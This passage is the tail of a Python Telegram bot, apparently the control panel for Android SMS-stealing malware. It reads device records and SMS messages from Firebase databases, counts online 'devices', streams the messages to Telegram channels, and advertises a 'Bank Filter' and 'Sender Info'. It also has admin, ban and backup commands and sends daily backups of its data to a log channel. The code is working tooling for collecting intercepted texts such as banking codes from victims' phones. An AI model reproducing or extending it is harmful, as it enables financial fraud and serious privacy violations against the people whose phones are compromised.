        for path in [f"/clients/{dev_id}/messages.json", f"/clients/{dev_id}/sms.json"]:
            msgs = await fb_get(session, fb, path)
            if msgs:
                count = 0
                for mid, md in msgs.items():
                    if count >= 3:
                        break
                    if isinstance(md, dict):
                        txt_ = f"🔍 <b>RAW MESSAGE #{count+1}</b>\n\n"
                        txt_ += f"📁 Path: <code>{path}</code>\n"
                        txt_ += f"🆔 ID: <code>{mid}</code>\n\n"
                        txt_ += "<b>Fields:</b>\n"
                        for k, v in md.items():
                            vs = str(v)[:80]
                            txt_ += f"• <code>{k}</code>: {html.escape(vs)}\n"
                        try:
                            await msg.answer(txt_[:4000], parse_mode="HTML")
                        except Exception:
                            await msg.answer(txt_[:4000])
                        count += 1
                found = True
                break
        if not found:
            await msg.answer("❌ No messages found in /messages or /sms paths.")
        return

    if text == "/testchannel":
        if not u["channels"]:
            await msg.answer("📭 Add a channel first.", reply_markup=kb_main(uid, d))
            return
        sent = 0
        for ch in u["channels"]:
            try:
                await bot.send_message(
                    ch["id"],
                    f"{e(E_BOLT, '⚡')} <b>TEST MESSAGE</b>\n"
                    "━━━━━━━━━━━━━━━━━━━\n"
                    f"Ye ek test message hai from <b>{BOT_NAME}</b>.\n"
                    "Agar ye dikh raha hai to channel working hai ✅\n"
                    "━━━━━━━━━━━━━━━━━━━\n"
                    f"👑 <b>{OWNER_NAME}</b>\n"
                    f"🚀 <i>Developed by {DEVELOPED_BY}</i>",
                    parse_mode="HTML",
                )
                sent += 1
            except Exception as ex:
                await msg.answer(f"❌ Failed {ch['title']}: {ex}")
        if sent:
            await msg.answer(f"✅ Sent test message to {sent} channel(s).", reply_markup=kb_main(uid, d))
        return

    if text == "/stats":
        session = get_session()
        total_devs = total_online = 0
        for fb in u["firebases"]:
            devs = await fb_get(session, fb, "/clients.json")
            total_devs += len(devs)
            total_online += sum(1 for v in devs.values() if _dev_online(v))
        st_data = u.get("stats", {})
        await msg.answer(
            f"{e(E_CHART, '📊')} <b>YOUR STATS</b>\n"
            "━━━━━━━━━━━━━━━━━━━\n"
            f"🔥 <b>Firebases</b> : {len(u['firebases'])}\n"
            f"📱 <b>Devices</b> : {total_online} online / {total_devs} total\n"
            f"📺 <b>Channels</b> : {len(u['channels'])}\n"
            f"💬 <b>Sent</b> : {st_data.get('sent',0)}\n"
            f"❌ <b>Rejected</b> : {st_data.get('rejected',0)}\n"
            f"📅 <b>Today</b> : {st_data.get('today',0)}\n"
            f"🐛 <b>Debug</b> : {'ON' if u.get('debug') else 'OFF'}",
            parse_mode="HTML",
            reply_markup=kb_main(uid, d),
        )
        return

    if text == "/admin":
        if not is_admin(uid, d):
            await msg.answer("🚫 Admin only.", reply_markup=kb_main(uid, d))
            return
        await msg.answer(
            f"👑 <b>ADMIN PANEL</b>\n"
            "━━━━━━━━━━━━━━━━━━━\n"
            f"👥 <b>Users</b> : {len(d['users'])}\n"
            f"🔥 <b>Firebases</b> : {sum(len(uu.get('firebases',[])) for uu in d['users'].values())}\n"
            f"📺 <b>Channels</b> : {sum(len(uu.get('channels',[])) for uu in d['users'].values())}\n"
            f"⚡ <b>Streams</b> : {len(_stream_tasks)}",
            parse_mode="HTML",
            reply_markup=kb_admin(),
        )
        return

    if text == "/backup":
        if not is_admin(uid, d):
            await msg.answer("🚫 Admin only.", reply_markup=kb_main(uid, d))
            return
        ts = datetime.now().strftime("%Y%m%d_%H%M%S")
        bf = f"bot_data_backup_{ts}.json"
        try:
            with open(bf, "w") as f:
                json.dump(d, f, indent=2)
            await msg.answer(f"✅ Backup created: <code>{bf}</code>", parse_mode="HTML")
        except Exception as ex:
            await msg.answer(f"❌ Backup failed: {ex}")
        return

    if text.startswith("/addadmin"):
        if uid != OWNER_ID:
            await msg.answer("🚫 Owner only.")
            return
        parts = text.split()
        if len(parts) < 2:
            await msg.answer("Usage: /addadmin ID")
            return
        try:
            nid = int(parts[1])
            d.setdefault("admins", [])
            if nid not in d["admins"]:
                d["admins"].append(nid)
                save(d)
                await msg.answer(f"✅ Admin added: {nid}")
            else:
                await msg.answer("⚠️ Already admin.")
        except Exception:
            await msg.answer("❌ Invalid ID.")
        return

    if text.startswith("/ban"):
        if not is_admin(uid, d):
            await msg.answer("🚫 Admin only.")
            return
        parts = text.split()
        if len(parts) < 2:
            await msg.answer("Usage: /ban ID")
            return
        try:
            bid = int(parts[1])
            d.setdefault("banned", [])
            if bid not in d["banned"]:
                d["banned"].append(bid)
                save(d)
                await msg.answer(f"✅ Banned: {bid}")
        except Exception:
            await msg.answer("❌ Invalid ID.")
        return

    if text.startswith("/unban"):
        if not is_admin(uid, d):
            await msg.answer("🚫 Admin only.")
            return
        parts = text.split()
        if len(parts) < 2:
            await msg.answer("Usage: /unban ID")
            return
        try:
            bid = int(parts[1])
            if bid in d.get("banned", []):
                d["banned"].remove(bid)
                save(d)
                await msg.answer(f"✅ Unbanned: {bid}")
        except Exception:
            await msg.answer("❌ Invalid ID.")
        return

    await msg.answer(
        "🤔 Samajh nahi aaya baby.\n\n"
        "Use the buttons below or /help:",
        reply_markup=kb_main(uid, d),
    )

# ══════════════════════════════════════════════
#  HEALTH SERVER
# ══════════════════════════════════════════════
async def health_server():
    async def health(request):
        return web.Response(text="ok")
    async def root(request):
        return web.Response(text=f"{BOT_NAME} running")
    app = web.Application()
    app.router.add_get("/", root)
    app.router.add_get("/healthz", health)
    runner = web.AppRunner(app)
    await runner.setup()
    port = int(os.getenv("PORT", 8080))
    site = web.TCPSite(runner, "0.0.0.0", port)
    await site.start()
    log.info(f"🌐 Healthcheck server on 0.0.0.0:{port}")

# ══════════════════════════════════════════════
#  DAILY BACKUP WORKER
# ══════════════════════════════════════════════
async def backup_worker(bot: Bot):
    await asyncio.sleep(60)
    while True:
        try:
            d = load()
            ts = datetime.now().strftime("%Y%m%d_%H%M%S")
            bf = f"bot_data_backup_{ts}.json"
            with open(bf, "w") as f:
                json.dump(d, f, indent=2)
            try:
                await bot.send_document(
                    FB_LOG_CH,
                    FSInputFile(bf, filename=bf),
                    caption=(
                        f"💾 <b>DAILY BACKUP</b>\n"
                        f"🕐 {datetime.now().strftime('%d/%m/%Y %H:%M')}\n"
                        f"👥 Users: {len(d['users'])}\n"
                        f"📦 Size: {os.path.getsize(bf)} bytes\n"
                        f"💎 <b>{BOT_NAME}</b> • <i>{DEVELOPED_BY}</i>"
                    ),
                    parse_mode="HTML",
                )
            except Exception as ex:
                log.warning(f"backup send err: {ex}")
            backups = sorted(glob.glob("bot_data_backup_*.json"))
            for old in backups[:-3]:
                try:
                    os.remove(old)
                except Exception:
                    pass
            log.info(f"💾 Backup: {bf}")
        except Exception as ex:
            log.error(f"backup err: {ex}")
        await asyncio.sleep(86400)

# ══════════════════════════════════════════════
#  MAIN
# ══════════════════════════════════════════════
async def main():
    d = load()
    bot = Bot(token=BOT_TOKEN)
    dp = Dispatcher(storage=MemoryStorage())
    dp.include_router(R)
    me = await bot.get_me()
    log.info(f"✅ @{me.username} — {BOT_NAME} v4.4 STARTED")
    await bot.delete_webhook(drop_pending_updates=True)
    asyncio.create_task(health_server())
    asyncio.create_task(backup_worker(bot))
    session = get_session()
    for uid_str, uu in d["users"].items():
        try:
            uid = int(uid_str)
        except Exception:
            continue
        for fb_url in uu.get("firebases", []):
            ensure_stream(bot, uid, fb_url, session)
    log.info(f"🔁 Restored {len(_stream_tasks)} streams")
    try:
        await bot.send_message(
            OWNER_ID,
            f"{e(E_FIRE, '🔥')} <b>{BOT_NAME} v4.4 ONLINE</b>\n"
            f"@{me.username}\n"
            f"{e(E_BOLT, '⚡')} SSE · Bank Filter · Sender Info\n"
            f"👑 <b>{OWNER_NAME}</b>\n"
            f"{e(E_ROCKET, '🚀')} <i>Developed by {DEVELOPED_BY}</i>",
            parse_mode="HTML",
        )
    except Exception as ex:
        log.warning(f"owner notify err: {ex}")
    await dp.start_polling(bot)

if __name__ == "__main__":
    try:
        import uvloop
        uvloop.install()
        log.info("🚀 UVLOOP ENABLED")
    except Exception:
        pass
    asyncio.run(main())
